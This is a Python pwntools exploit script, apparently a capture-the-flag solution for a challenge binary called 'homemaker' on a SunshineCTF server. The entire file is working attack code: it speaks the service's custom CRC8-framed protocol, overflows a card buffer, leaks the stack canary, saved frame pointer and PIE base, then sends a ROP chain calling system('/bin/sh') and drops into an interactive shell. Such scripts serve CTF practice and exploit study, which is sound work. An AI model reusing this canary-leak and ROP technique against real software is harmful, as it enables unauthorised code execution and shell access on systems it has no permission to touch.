#!/usr/bin/env python3
from pwn import *

elf = context.binary = ELF("homemaker", checksec=False)
io = remote("sunshinectf.games", 26008)


def crc8(data):
    p = 0
    for byte in data:
        p ^= byte
        for _ in range(8):
            p = ((p << 1) ^ 0x2F) & 0xFF if p & 0x80 else (p << 1) & 0xFF
    return p


def send(body):
    io.send(p16(0x1B5B, endian="big") + p16(len(body), endian="big")
            + body + p8(crc8(body)) + p16(0x1B5C, endian="big"))
    n = u16(io.recvn(4)[2:], endian="big")
    return io.recvn(n + 3)[1:n]


io.recvuntil(b"CONTINUE <<\n\n")
send(b"\x01" + p32(0x1337C35F, endian="big"))            # Step 1: ENERGIZE

card = bytearray(b"\x02" + b"A" * 256)                   # Step 2: Overflow the capacity field
while crc8(card) != 0xFF:
    card[-1] = (card[-1] + 1) % 256
send(bytes(card))

drum = send(b"\x03")                                     # Step 3: READOUT, leak PIE and stack addresses, and canary
canary, rbp, ret = (u64(drum[i:i + 8]) for i in (264, 272, 280))
elf.address = ret - 0x1B05                               # Rebase the ELF for ROP gadgets
rop = ROP(elf)
log.success("canary %#x  rbp %#x  pie %#x" % (canary, rbp, elf.address))

ret_gadget = rop.find_gadget(["ret"]).address
pop_rdi = rop.find_gadget(["pop rdi", "ret"]).address
drum_addr = rbp - 0x130          # Calculate stack address based off RBP
binsh = drum_addr + 320          # Address to binsh

payload = b"A" * 264
payload += p64(canary)
payload += p64(rbp)
payload += p64(ret_gadget)        # For Movaps
payload += p64(pop_rdi)
payload += p64(binsh)
payload += p64(elf.plt["system"])
payload += b"A" * 8               # Fill return from system
payload += b"/bin/sh\x00"
send(b"\x02" + payload)           # Step 4: Send the ROP chain

send(b"\x04")                     # Step 5: POWERDOWN. Trigger the exploit
io.interactive()
